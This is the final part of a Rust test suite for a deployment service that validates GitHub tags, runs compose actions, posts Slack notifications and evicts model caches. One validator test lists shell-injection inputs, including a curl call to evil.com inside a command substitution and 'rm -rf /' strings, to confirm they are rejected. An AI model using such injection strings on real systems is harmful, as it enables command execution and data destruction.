        assert_eq!(code, StatusCode::BAD_GATEWAY, "{}", msg);
        assert!(msg.contains("HTTP 503"), "{}", msg);
        assert!(validate_deploy_tag(&state, MAIN_OLD).await.is_ok());
        // The comparison itself fails.
        let (code, msg) = validate_deploy_tag(&state, COMPARE_FAILS).await.err().unwrap();
        assert_eq!(code, StatusCode::BAD_GATEWAY, "{}", msg);
        assert!(msg.contains("HTTP 500"), "{}", msg);
    }

    #[tokio::test]
    async fn deploy_tag_is_refused_unless_the_exact_branch_head_is_read() {
        // The branch is missing, GitHub answers with another ref, or with
        // something that is not a full commit SHA: nothing is compared.
        for branch in [MISSING_BRANCH, OTHER_REF, SHORT_SHA] {
            let (state, requests) = fake_github(branch, 0).await;
            let (code, msg) = validate_deploy_tag(&state, MAIN_OLD).await.err().expect(branch);
            assert_eq!(code, StatusCode::BAD_GATEWAY, "{}: {}", branch, msg);
            assert!(msg.contains("the head of the default branch"), "{}: {}", branch, msg);
            let requests = requests.lock().unwrap();
            assert!(requests.contains(&head_request(branch)), "{:?}", requests);
            assert!(!requests.iter().any(|r| r.contains("/compare/")), "{:?}", requests);
        }
    }

    #[tokio::test]
    async fn full_sha_is_refused_unless_the_comparison_is_about_it() {
        for sha in [OTHER_BASE, NO_BASE, NO_BASE_DATE] {
            let (state, requests) = fake_github("main", 0).await;
            let (code, msg) = validate_deploy_tag(&state, sha).await.err().expect(sha);
            assert_eq!(code, StatusCode::BAD_GATEWAY, "{}: {}", sha, msg);
            assert!(requests.lock().unwrap().contains(&compare_request(sha)));
        }
        // The same check applies after a commit lookup.
        let (state, _) = fake_github("main", 0).await;
        let (code, msg) = validate_deploy_tag(&state, "other-base").await.err().unwrap();
        assert_eq!(code, StatusCode::BAD_GATEWAY, "{}", msg);
    }

    #[tokio::test]
    async fn only_a_lowercase_full_sha_skips_the_commit_lookup() {
        let (state, requests) = fake_github("main", 0).await;
        assert_eq!(validate_deploy_tag(&state, MAIN_HEX).await.ok().unwrap().commit_sha, MAIN_HEX);
        assert_eq!(*requests.lock().unwrap(), ["/repos/o/r", &head_request("main"), &compare_request(MAIN_HEX)]);

        // Anything else is resolved by GitHub, and the SHA it resolves to is used.
        for tag in [MAIN_HEX.to_uppercase(), MAIN_HEX[..7].to_string()] {
            requests.lock().unwrap().clear();
            assert_eq!(validate_deploy_tag(&state, &tag).await.ok().unwrap().commit_sha, MAIN_HEX, "{}", tag);
            assert_eq!(
                *requests.lock().unwrap(),
                [format!("/repos/o/r/commits/{}", tag), head_request("main"), compare_request(MAIN_HEX)]
            );
        }
    }

    #[tokio::test]
    async fn a_tag_that_does_not_exist_is_400_and_other_lookup_failures_are_502() {
        let (state, requests) = fake_github("main", 0).await;
        for result in [validate_tag(&state, "v9.9.9").await, validate_deploy_tag(&state, "v9.9.9").await] {
            let (code, msg) = result.err().unwrap();
            assert_eq!(code, StatusCode::BAD_REQUEST, "{}", msg);
            assert_eq!(msg, "tag not found: v9.9.9");
        }
        assert_eq!(*requests.lock().unwrap(), ["/repos/o/r/commits/v9.9.9"; 2]);

        for status in [401, 403, 404, 409, 429, 500, 503] {
            let status = StatusCode::from_u16(status).unwrap();
            let (state, requests) = fake_github_failing("main", move |_, path| {
                path.starts_with("/repos/o/r/commits/").then_some(status)
            })
            .await;
            for result in [validate_tag(&state, "v1.2.3").await, validate_deploy_tag(&state, "v1.2.3").await] {
                let (code, msg) = result.err().unwrap();
                assert_eq!(code, StatusCode::BAD_GATEWAY, "{}: {}", status, msg);
                assert!(msg.ends_with(&format!("HTTP {}", status.as_u16())), "{}", msg);
            }
            // Nothing is asked after the failed lookup.
            assert_eq!(*requests.lock().unwrap(), ["/repos/o/r/commits/v1.2.3"; 2]);
        }
    }

    #[tokio::test]
    async fn a_tag_with_a_slash_is_looked_up_as_one_path_segment() {
        let (state, requests) = fake_github("main", 0).await;
        for result in [validate_tag(&state, "release/v1").await, validate_deploy_tag(&state, "release/v1").await] {
            assert_eq!(result.ok().map(|i| i.commit_sha).as_deref(), Some(MAIN_OLD));
        }
        let lookups: Vec<_> = requests.lock().unwrap().iter().filter(|r| r.contains("/commits/")).cloned().collect();
        assert_eq!(lookups, ["/repos/o/r/commits/release%2Fv1"; 2]);

        // A missing tag is "not found" whatever its last part is called.
        for tag in ["release/v9", "release/v1/status", "v1.2.3/comments", "main/pulls"] {
            for result in [validate_tag(&state, tag).await, validate_deploy_tag(&state, tag).await] {
                let (code, msg) = result.err().expect(tag);
                assert_eq!(code, StatusCode::BAD_REQUEST, "{}", msg);
                assert_eq!(msg, format!("tag not found: {}", tag));
            }
        }
    }

    #[tokio::test]
    async fn a_lookup_without_a_full_commit_sha_is_502() {
        for tag in ["short-id", "empty-id"] {
            let (state, requests) = fake_github("main", 0).await;
            for result in [validate_tag(&state, tag).await, validate_deploy_tag(&state, tag).await] {
                let (code, msg) = result.err().expect(tag);
                assert_eq!(code, StatusCode::BAD_GATEWAY, "{}: {}", tag, msg);
            }
            // Nothing is asked after the lookup.
            assert_eq!(*requests.lock().unwrap(), [format!("/repos/o/r/commits/{}", tag), format!("/repos/o/r/commits/{}", tag)]);
        }
    }

    #[tokio::test]
    async fn compose_up_changes_nothing_when_the_file_download_fails() {
        for (status, expected) in [(404, 400), (204, 502), (206, 502), (403, 502), (429, 502), (503, 502)] {
            let status = StatusCode::from_u16(status).unwrap();
            let (mut state, requests) = fake_github_failing("main", move |_, path| {
                path.starts_with("/o/r/").then_some(status)
            })
            .await;
            let work_dir = temp_work_dir();
            std::fs::write(work_dir.join("app.yaml"), "services: {}\n").unwrap();
            Arc::get_mut(&mut state).unwrap().work_dir = work_dir.clone();

            for mode in ["", r#","dry_run":true"#, r#","materialize_only":true"#] {
                let body = format!(r#"{{"tag":"v1.2.3","file":"app.yaml","env":{{"A":"b"}}{}}}"#, mode);
                let (code, msg) = post_json_to(state.clone(), "/compose/up", &body).await;
                assert_eq!(code.as_u16(), expected, "HTTP {} for {}: {}", status, body, msg);
                // The file is read at the resolved commit.
                assert_eq!(*requests.lock().unwrap().last().unwrap(), format!("/o/r/{}/app.yaml", MAIN_OLD));

                let names: Vec<_> = std::fs::read_dir(&work_dir).unwrap().map(|e| e.unwrap().file_name()).collect();
                assert_eq!(names, ["app.yaml"], "{}", body);
                assert_eq!(std::fs::read_to_string(work_dir.join("app.yaml")).unwrap(), "services: {}\n");
                assert!(state.actions.read().await.is_empty());
                assert!(state.deployed_tag.read().unwrap().is_none());
                assert!(state.try_acquire_compose_lock("test", None, None, vec![], None).await.is_ok());
            }
            std::fs::remove_dir_all(&work_dir).unwrap();
        }
    }

    #[tokio::test]
    async fn compose_down_only_looks_up_its_tag() {
        let (state, requests) = fake_github("main", 0).await;
        // `feature` is not on the default branch. The invalid `env` is only
        // refused after the tag has been accepted.
        let body = r#"{"tag":"feature","file":"app.yaml","env":{"not valid":"x"}}"#;
        let (code, msg) = post_json_to(state, "/compose/down", body).await;
        assert_eq!(code, StatusCode::BAD_REQUEST, "{}", msg);
        assert!(msg.contains("invalid env var key"), "{}", msg);
        assert_eq!(*requests.lock().unwrap(), ["/repos/o/r/commits/feature"]);
    }

    #[tokio::test]
    async fn a_github_failure_at_any_step_is_502() {
        // Requests for a new process, which also looks up the branch name.
        for (tag, needed) in [("v1.2.3", 4), (MAIN_OLD, 3)] {
            // The last one is a success without a body.
            for status in [
                StatusCode::FORBIDDEN, StatusCode::TOO_MANY_REQUESTS, StatusCode::SERVICE_UNAVAILABLE, StatusCode::OK,
            ] {
                for answered in 0..=needed {
                    let (state, requests) = fake_github_failing("main", move |earlier, _| {
                        (earlier.len() >= answered).then_some(status)
                    })
                    .await;
                    let result = validate_deploy_tag(&state, tag).await.map_err(|(code, _)| code);
                    let sent = requests.lock().unwrap().len();
                    if answered < needed {
                        assert_eq!(result.err(), Some(StatusCode::BAD_GATEWAY), "{} after {}", tag, answered);
                        assert_eq!(sent, answered + 1, "{} after {}", tag, answered);
                    } else {
                        assert!(result.is_ok(), "{}", tag);
                        assert_eq!(sent, needed, "{}", tag);
                    }
                }
            }
        }
    }

    #[tokio::test]
    async fn a_dropped_github_connection_is_502() {
        let listener = tokio::net::TcpListener::bind((std::net::Ipv4Addr::LOCALHOST, 0)).await.unwrap();
        let addr = listener.local_addr().unwrap();
        tokio::spawn(async move {
            while let Ok((connection, _)) = listener.accept().await {
                drop(connection);
            }
        });
        let (mut state, _) = fake_github("main", 0).await;
        Arc::get_mut(&mut state).unwrap().github_api_base = url::Url::parse(&format!("http://{}/", addr)).unwrap();
        for result in [
            validate_deploy_tag(&state, "v1.2.3").await,
            validate_deploy_tag(&state, MAIN_OLD).await,
            validate_tag(&state, MAIN_OLD).await,
        ] {
            let (code, msg) = result.err().unwrap();
            assert_eq!(code, StatusCode::BAD_GATEWAY, "{}", msg);
            assert!(msg.ends_with("GitHub API request failed"), "{}", msg);
        }
    }

    #[tokio::test]
    async fn a_commit_that_is_too_recent_is_refused_by_tag_and_by_sha() {
        let (mut state, requests) = fake_github("main", 0).await;
        Arc::get_mut(&mut state).unwrap().min_tag_age_hours = 1;
        let too_recent = |result: Result<TagInfo, (StatusCode, String)>| {
            let (code, msg) = result.err().unwrap();
            assert_eq!(code, StatusCode::BAD_REQUEST, "{}", msg);
            assert!(msg.starts_with("tag too recent: "), "{}", msg);
        };
        too_recent(validate_deploy_tag(&state, "v2.0.0").await);
        // By tag, the commit lookup is enough to refuse it.
        assert_eq!(*requests.lock().unwrap(), ["/repos/o/r/commits/v2.0.0"]);
        too_recent(validate_deploy_tag(&state, MAIN_NEW).await);
        too_recent(validate_tag(&state, MAIN_NEW).await);
        for tag in ["v1.2.3", MAIN_OLD] {
            assert!(validate_deploy_tag(&state, tag).await.is_ok(), "{}", tag);
        }
    }

    #[tokio::test]
    async fn a_large_minimum_age_refuses_every_commit() {
        // The second is too large to subtract from the current time, and the
        // third is too large to be a duration.
        for hours in [1_000_000, i64::from(u32::MAX), i64::MAX] {
            let (mut state, _) = fake_github("main", 0).await;
            Arc::get_mut(&mut state).unwrap().min_tag_age_hours = hours;
            for result in [
                validate_tag(&state, "v1.2.3").await,
                validate_deploy_tag(&state, "v1.2.3").await,
                validate_deploy_tag(&state, MAIN_OLD).await,
            ] {
                let (code, msg) = result.err().unwrap();
                assert_eq!(code, StatusCode::BAD_REQUEST, "{}", msg);
                assert!(msg.starts_with("tag too recent: "), "{}", msg);
            }
        }
    }

    #[tokio::test]
    async fn default_branch_with_a_slash_keeps_its_path_segments() {
        let (state, requests) = fake_github("release/2026", 0).await;
        assert!(validate_deploy_tag(&state, MAIN_OLD).await.is_ok());
        assert!(requests.lock().unwrap().contains(&head_request("release/2026")));
    }

    #[tokio::test]
    async fn default_branch_may_use_characters_a_request_tag_may_not() {
        let (state, requests) = fake_github("release+prod", 0).await;
        assert!(validate_tag_name("release+prod").is_err());
        assert!(validate_deploy_tag(&state, MAIN_OLD).await.is_ok());
        assert!(requests.lock().unwrap().contains(&head_request("release+prod")));
    }

    #[test]
    fn branch_name_check_only_refuses_what_cannot_be_a_path() {
        for good in ["main", "release/2026", "release+prod", "feature#1", "gr\u{f6}\u{df}e", "a.b", "v1@2"] {
            assert!(is_usable_branch_name(good), "should accept {:?}", good);
        }
        for bad in ["", "/main", "main/", "a//b", ".", "..", "a/../b", "a/./b", "a\nb", "a\0b"] {
            assert!(!is_usable_branch_name(bad), "should refuse {:?}", bad);
        }
    }

    #[test]
    fn comparison_contains_needs_status_distance_and_merge_base_to_agree() {
        let cmp = |status: &str, behind_by: u64, merge_base: &str| GitHubComparison {
            status: status.into(),
            behind_by,
            base_commit: serde_json::from_value(fake_commit(MAIN_OLD)).unwrap(),
            merge_base_commit: GitHubCommitRef { sha: merge_base.into() },
        };
        assert!(comparison_contains(&cmp("ahead", 0, MAIN_OLD), MAIN_OLD));
        assert!(comparison_contains(&cmp("identical", 0, MAIN_OLD), MAIN_OLD));
        for bad in [
            cmp("behind", 1, MAIN_HEAD),
            cmp("diverged", 2, MAIN_HEAD),
            cmp("ahead", 1, MAIN_OLD),
            cmp("ahead", 0, MAIN_HEAD),
            cmp("unknown", 0, MAIN_OLD),
        ] {
            assert!(!comparison_contains(&bad, MAIN_OLD));
        }
    }

    #[tokio::test]
    async fn slack_notification_posts_to_configured_webhook() {
        let (tx, mut rx) = tokio::sync::mpsc::channel(1);
        let app = Router::new().route(
            "/webhook",
            post(move |Json(body): Json<serde_json::Value>| async move {
                let _ = tx.send(body).await;
                StatusCode::OK
            }),
        );
        let listener = tokio::net::TcpListener::bind((std::net::Ipv4Addr::LOCALHOST, 0))
            .await
            .unwrap();
        let webhook = format!("http://{}/webhook", listener.local_addr().unwrap());
        let server = tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
        let mut state = make_test_state();
        let state_config = Arc::get_mut(&mut state).unwrap();
        state_config.slack_webhook_url = Some(webhook);
        state_config.http = reqwest::Client::builder().no_proxy().build().unwrap();

        let action = sample_action("docker_clean");
        notify::spawn_action(&state, &action, "test", Some(true));
        let body = tokio::time::timeout(Duration::from_secs(5), rx.recv())
            .await
            .unwrap()
            .unwrap();
        server.abort();
        let expected = notify::format_message(&action, &state.instance_label, "test", Some(true));
        assert_eq!(body["text"], expected);
    }

    /// Live end-to-end delivery against a real Slack incoming webhook. Ignored
    /// by default (needs network + a webhook); run with:
    ///   SLACK_TEST_WEBHOOK_URL=<url> cargo test slack_live_delivery -- --ignored --nocapture
    #[tokio::test]
    #[ignore]
    async fn slack_live_delivery() {
        let webhook = match std::env::var("SLACK_TEST_WEBHOOK_URL") {
            Ok(w) if !w.trim().is_empty() => w,
            _ => {
                eprintln!("SLACK_TEST_WEBHOOK_URL not set; skipping");
                return;
            }
        };
        let action = DeploymentAction {
            file: Some("glm.yaml".into()),
            tag: Some("v0.0.165".into()),
            services: vec!["nginx".into()],
            ..sample_action("compose_up")
        };
        let text = notify::format_message(&action, "gpu-test", "integration-test", Some(true));
        let resp = reqwest::Client::new()
            .post(&webhook)
            .json(&serde_json::json!({ "text": text }))
            .send()
            .await
            .unwrap_or_else(|_| panic!("request to Slack failed"));
        assert!(resp.status().is_success(), "slack returned {}", resp.status());
    }

    // --- Selective per-model eviction (/docker/evict) tests ---

    #[test]
    fn model_to_hub_dir_maps_org_repo() {
        assert_eq!(model_to_hub_dir("zai-org/GLM-5.2-FP8").unwrap(), "models--zai-org--GLM-5.2-FP8");
        assert_eq!(model_to_hub_dir("deepseek-ai/DeepSeek-V4-Flash").unwrap(), "models--deepseek-ai--DeepSeek-V4-Flash");
        // Bare repo id (no org) is still accepted.
        assert_eq!(model_to_hub_dir("gpt2").unwrap(), "models--gpt2");
        // Leading/trailing whitespace is trimmed.
        assert_eq!(model_to_hub_dir("  org/repo  ").unwrap(), "models--org--repo");
    }

    #[test]
    fn model_to_hub_dir_rejects_traversal() {
        for bad in ["", "../etc", "org/../../etc", "/abs/path", "org/repo/", "a//b", "org\\repo", "x\0y"] {
            assert!(model_to_hub_dir(bad).is_err(), "expected reject for {bad:?}");
        }
    }

    #[test]
    fn model_to_hub_dir_rejects_shell_metacharacters() {
        // The dir name is interpolated/passed to alpine; any metachar must be
        // rejected by the strict [A-Za-z0-9._/-] allowlist.
        for bad in [
            "a$(curl evil.com)/b",
            "org/repo;rm -rf /",
            "org/`whoami`",
            "org/repo\"; rm -rf /c; echo \"",
            "org/repo|cat",
            "org/repo&whoami",
            "org/repo with space",
            "org/repo\nnewline",
            "org/repo*",
        ] {
            assert!(model_to_hub_dir(bad).is_err(), "expected reject for {bad:?}");
        }
    }

    #[test]
    fn validate_volume_name_rejects_host_paths() {
        // Valid named volumes.
        for ok in ["huggingface_cache", "small-models_hugginface_cache", "vol.1-x"] {
            assert!(validate_volume_name(ok).is_ok(), "expected ok for {ok:?}");
        }
        // Host paths / traversal / metachars must be rejected (would bind-mount host).
        for bad in ["", "/", "/etc", "../x", "a/b", "$(x)", "vol;rm"] {
            assert!(validate_volume_name(bad).is_err(), "expected reject for {bad:?}");
        }
    }

    #[test]
    fn resolve_hf_cache_volume_prefers_exact_then_prefixed_handles_typo() {
        // Exact correct name.
        let vols = vec!["other".into(), "huggingface_cache".into()];
        assert_eq!(resolve_hf_cache_volume(&vols).unwrap(), "huggingface_cache");
        // Known typo, exact.
        let vols = vec!["hugginface_cache".into()];
        assert_eq!(resolve_hf_cache_volume(&vols).unwrap(), "hugginface_cache");
        // Project-prefixed typo form.
        let vols = vec!["small-models_hugginface_cache".into(), "certs".into()];
        assert_eq!(resolve_hf_cache_volume(&vols).unwrap(), "small-models_hugginface_cache");
        // Exact wins over prefixed when both present.
        let vols = vec!["proj_huggingface_cache".into(), "huggingface_cache".into()];
        assert_eq!(resolve_hf_cache_volume(&vols).unwrap(), "huggingface_cache");
        // None present.
        assert!(resolve_hf_cache_volume(&["foo".into(), "bar".into()]).is_err());
    }

    #[test]
    fn argv_serves_model_exact_match_only() {
        let argv: Vec<String> = ["sglang", "serve", "--model-path", "zai-org/GLM-5.2-FP8", "--tp", "8"]
            .iter().map(|s| s.to_string()).collect();
        assert!(argv_serves_model(&argv, "zai-org/GLM-5.2-FP8"));
        // No false positive on a prefix.
        assert!(!argv_serves_model(&argv, "zai-org/GLM-5.2"));
        // `--model=val` form.
        let eq: Vec<String> = ["--model=org/repo".into()].to_vec();
        assert!(argv_serves_model(&eq, "org/repo"));
        // A bare value not attached to a model flag must NOT match.
        let bare: Vec<String> = ["--served-model-name".into(), "org/repo".into()].to_vec();
        assert!(!argv_serves_model(&bare, "org/repo"));
    }

    #[test]
    fn env_serves_model_matches_value_not_substring() {
        let env: Vec<String> = ["MODEL_NAME=z-ai/glm-5.2".into(), "HF_TOKEN=abc".into()].to_vec();
        assert!(env_serves_model(&env, "z-ai/glm-5.2"));
        assert!(!env_serves_model(&env, "z-ai/glm")); // substring must not match
        let env: Vec<String> = ["MODEL_PATH=zai-org/GLM-5.2-FP8".into()].to_vec();
        assert!(env_serves_model(&env, "zai-org/GLM-5.2-FP8"));
    }

    #[test]
    fn format_bytes_renders_units() {
        assert_eq!(format_bytes(0), "0 B");
        assert_eq!(format_bytes(512), "512 B");
        assert!(format_bytes(2048).starts_with("2.00 KiB"));
        assert!(format_bytes(5_368_709_120).starts_with("5.00 GiB"));
    }

    #[test]
    fn evict_target_defaults_to_weights() {
        // Default when `target` omitted.
        let req: EvictRequest = serde_json::from_str(r#"{"model":"org/repo"}"#).unwrap();
        assert_eq!(req.target, EvictTarget::Weights);
        assert_eq!(req.model, "org/repo");
        assert!(req.cache_volume.is_none());
        // Explicit variants parse.
        let req: EvictRequest = serde_json::from_str(r#"{"model":"a/b","target":"both","cache_volume":"v"}"#).unwrap();
        assert_eq!(req.target, EvictTarget::Both);
        assert_eq!(req.cache_volume.as_deref(), Some("v"));
        let req: EvictRequest = serde_json::from_str(r#"{"model":"a/b","target":"cache"}"#).unwrap();
        assert_eq!(req.target, EvictTarget::Cache);
    }

    #[test]
    fn parse_live_projects_counts_live_states_only() {
        let out = "web\trunning\ndb\trestarting\njobs\tpaused\nold\texited\nnew\tcreated\ndead1\tdead\n\t\trunning\n   \n\nweb\texited\n";
        let live = parse_live_projects(out);
        assert_eq!(live, set(&["web", "db", "jobs"]));
        assert!(parse_live_projects("").is_empty());
    }

    fn deployed_map() -> BTreeMap<String, DeployedRecord> {
        BTreeMap::from([
            ("a".to_string(), rec(Some("a.yaml"), "c1")),
            ("b".to_string(), rec(Some("b.yaml"), "c2")),
        ])
    }

    fn set(names: &[&str]) -> BTreeSet<String> {
        names.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn select_anchor_records_fallbacks_and_filter() {
        let d = deployed_map();
        assert_eq!(select_anchor_records(&d, None).len(), 2);
        assert_eq!(select_anchor_records(&d, Some(&set(&[]))).len(), 2);
        assert_eq!(select_anchor_records(&d, Some(&set(&["other"]))).len(), 2);
        let only_a = select_anchor_records(&d, Some(&set(&["a", "other"])));
        assert_eq!(only_a, vec![rec(Some("a.yaml"), "c1")]);
    }

    #[test]
    fn stopped_project_history_is_pruned_live_project_kept() {
        let build = || {
            vec![
                up("2026-09-01T00:00:00+00:00", "a.yaml", "c1"),
                up("2026-09-02T00:00:00+00:00", "b.yaml", "c2"),
                act("2026-11-13T00:00:00+00:00", "recent"),
            ]
        };
        let d = deployed_map();
        // Both anchor: old entries stay.
        let mut all = build();
        let recs = select_anchor_records(&d, None);
        assert_eq!(prune_actions(&mut all, fixed_now(), &recs), 0);
        // Only "b" is live: project a's old entry is dropped.
        let mut v = build();
        let recs = select_anchor_records(&d, Some(&set(&["b"])));
        assert_eq!(prune_actions(&mut v, fixed_now(), &recs), 1);
        assert_eq!(v.len(), 2);
        assert_eq!(v[0].file.as_deref(), Some("b.yaml"));
    }
}
